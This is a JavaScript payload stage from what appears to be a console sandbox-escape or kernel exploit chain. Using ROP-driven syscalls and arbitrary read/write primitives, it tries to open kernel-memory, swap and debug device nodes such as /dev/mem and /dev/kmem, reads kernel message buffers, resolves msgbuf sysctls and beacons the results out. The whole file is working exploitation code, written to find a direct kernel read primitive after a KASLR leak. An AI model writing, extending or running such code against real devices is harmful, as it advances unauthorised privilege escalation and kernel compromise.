// Avenues D + B — non-destructive sandbox read-surface sweep.
//
// D: open() the cdev nodes the prior devsweep.js (34 nodes) never tried, focused on
//    the kernel-memory / crash-dump / debug class most likely to be a direct read
//    primitive (/dev/mem, /dev/kmem, /dev/physmem, swap, dump, snapshot, ...). Open
//    only -> fd-or-errno. If any opens, a follow-up decompiles its d_read/d_mmap.
// B: for the message-buffer nodes (/dev/log, /dev/klog, /dev/console), open O_RDONLY|
//    O_NONBLOCK and read() 0x80 bytes into a scratch buffer (fd forwarded open->read),
//    beacon the byte count + first bytes. Plus name2oid resolves kern.msgbuf /
//    kern.msgbufsize (one __sysctl each, beacons the numeric oid for a later read).
//
// Fully NON-DESTRUCTIVE: open(O_NONBLOCK) can't block the pivot; read() is read-only;
// name2oid only translates a string. Opened fds are leaked (process-lifetime, cheaper
// on ROP budget than forwarding each into close). Cannot panic.
//
// We already have KASLR from F12, so msgbuf's value is only interesting if it leaks
// heap/object addresses; the real prize is any node in D that opens. Swap over
// payload.js; reopen the User's Guide. Lint: ./lint.sh devread_sweep.js

const SYS_READ = 0x3;
const SYS_OPEN = 0x5;
const SYS___SYSCTL = 0xca;
// O_RDONLY (=0), O_RDWR (=2), O_NONBLOCK (=0x4) come from core.js — do not redeclare.

// D: untried, high-value nodes (none overlap devsweep.js's 34). Kernel-memory and
// crash-dump nodes first (a direct read if any is sandbox-open), then debug/misc.
const DEVS = [
  '/dev/mem', '/dev/kmem', '/dev/physmem', '/dev/pmem',
  '/dev/snapshot', '/dev/dump', '/dev/ntb0.coredump',
  '/dev/ssd0.swap', '/dev/ssd0.swapcrypt', '/dev/da0', '/dev/cd0',
  '/dev/kmbp', '/dev/gvmlog', '/dev/kprofile', '/dev/metadbg',
  '/dev/ctty', '/dev/devctl', '/dev/devctl2', '/dev/devstat',
  '/dev/dbggc', '/dev/dldbg', '/dev/auditpipe', '/dev/acm', '/dev/bpf',
  '/dev/ntb0.system', '/dev/ntb0.system1', '/dev/sbram', '/dev/sflash0',
  '/dev/sc_cmd', '/dev/sc_error', '/dev/aout', '/dev/rng', '/dev/random',
  '/dev/hmd_mmap', '/dev/icc_configuration', '/dev/icc_power',
  '/dev/deci_stdout', '/dev/deci_tty0', '/dev/vce', '/dev/gbase',
];

// B: message-buffer nodes to open+read.
const READ_TARGETS = ['/dev/log', '/dev/klog', '/dev/console'];
// B: sysctl names to resolve to a numeric oid (read side is a follow-up run).
const OID_NAMES = ['kern.msgbuf', 'kern.msgbufsize'];

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function cstr(s) {
  const p = malloc(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i));
  write8(p + s.length, 0);
  return p;
}

let plan = null;

function poc_run() {
  const calls = [];
  const push = (c) => { calls.push(c); return calls.length - 1; };

  // --- D: open-sweep ---
  const devSlots = [];
  for (const nm of DEVS) devSlots.push(push(poc_syscall(SYS_OPEN, [cstr(nm), O_RDWR | O_NONBLOCK, 0])));

  // --- B1: open+read the msgbuf nodes (fd forwarded open -> read) ---
  const reads = [];
  for (const nm of READ_TARGETS) {
    const buf = malloc(0x80);
    for (let i = 0; i < 0x80; i++) write8(buf + i, 0);
    const openCall = poc_syscall(SYS_OPEN, [cstr(nm), O_RDONLY | O_NONBLOCK, 0]);
    const readCall = poc_syscall(SYS_READ, [0, buf, 0x80]);  // arg0 fd patched by forward
    openCall.forward = [{ to: readCall, arg: 0 }];
    const openIdx = push(openCall);
    const readIdx = push(readCall);
    reads.push({ name: nm, buf: buf, openSlot: openIdx, readSlot: readIdx });
  }

  // --- B2: name2oid for the msgbuf sysctls (magic mib {0,3}) ---
  const oids = [];
  const mib = malloc(8);
  write32(mib, 0); write32(mib + 4, 3);
  for (const name of OID_NAMES) {
    const oidbuf = malloc(0x30);
    for (let i = 0; i < 0x30; i++) write8(oidbuf + i, 0);
    const oidlen = malloc(8);
    write32(oidlen, 0x30); write32(oidlen + 4, 0);
    const nbuf = cstr(name);
    const idx = push(poc_syscall(SYS___SYSCTL, [mib, 2, oidbuf, oidlen, nbuf, name.length]));
    oids.push({ name: name, oidbuf: oidbuf, oidlen: oidlen, slot: idx });
  }

  // getpid auto-prepended at slot 0 => calls[j] result is at RESULT slot j+1.
  plan = { devSlots: devSlots, reads: reads, oids: oids };
  return calls;
}

function hexbytes(addr, n) {
  let s = '';
  for (let i = 0; i < n; i++) {
    const b = read8(addr + i) & 0xff;
    s += (b < 0x10 ? '0' : '') + b.toString(16);
  }
  return s;
}

function poc_main() {
  if (!plan) { beacon('DRSWEEP', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + (i + 1) * 8, true);  // +1 for prepended getpid

  // D results
  const opened = [];
  for (let j = 0; j < DEVS.length; j++) {
    const ret = slot(plan.devSlots[j]);
    if (ret >= 0) opened.push(`${DEVS[j]}=${ret}`);
    beacon('DEV', `${DEVS[j]} ret=${ret}`);
    if ((j & 7) === 7) flush_beacons();
  }
  flush_beacons();
  beacon('DRSWEEP', `opened=${opened.length}/${DEVS.length} [${opened.join(' ')}]`);
  flush_beacons();

  // B1 reads
  for (const r of plan.reads) {
    const openRet = slot(r.openSlot);
    const readRet = slot(r.readSlot);
    const head = readRet > 0 ? hexbytes(r.buf, Math.min(readRet, 32)) : '';
    beacon('DREAD', `${r.name} open=${openRet} read=${readRet} head=${head}`);
  }
  flush_beacons();

  // B2 name2oid
  for (const o of plan.oids) {
    const ret = slot(o.slot);
    const bytes = read32(o.oidlen) & 0xffff;
    let oid = '';
    for (let i = 0; i + 4 <= bytes && i < 0x30; i += 4) oid += (oid ? '.' : '') + (read32(o.oidbuf + i) >>> 0);
    beacon('DOID', `${o.name} ret=${ret} oidlen=${bytes} oid=${oid}`);
  }
  flush_beacons();
}
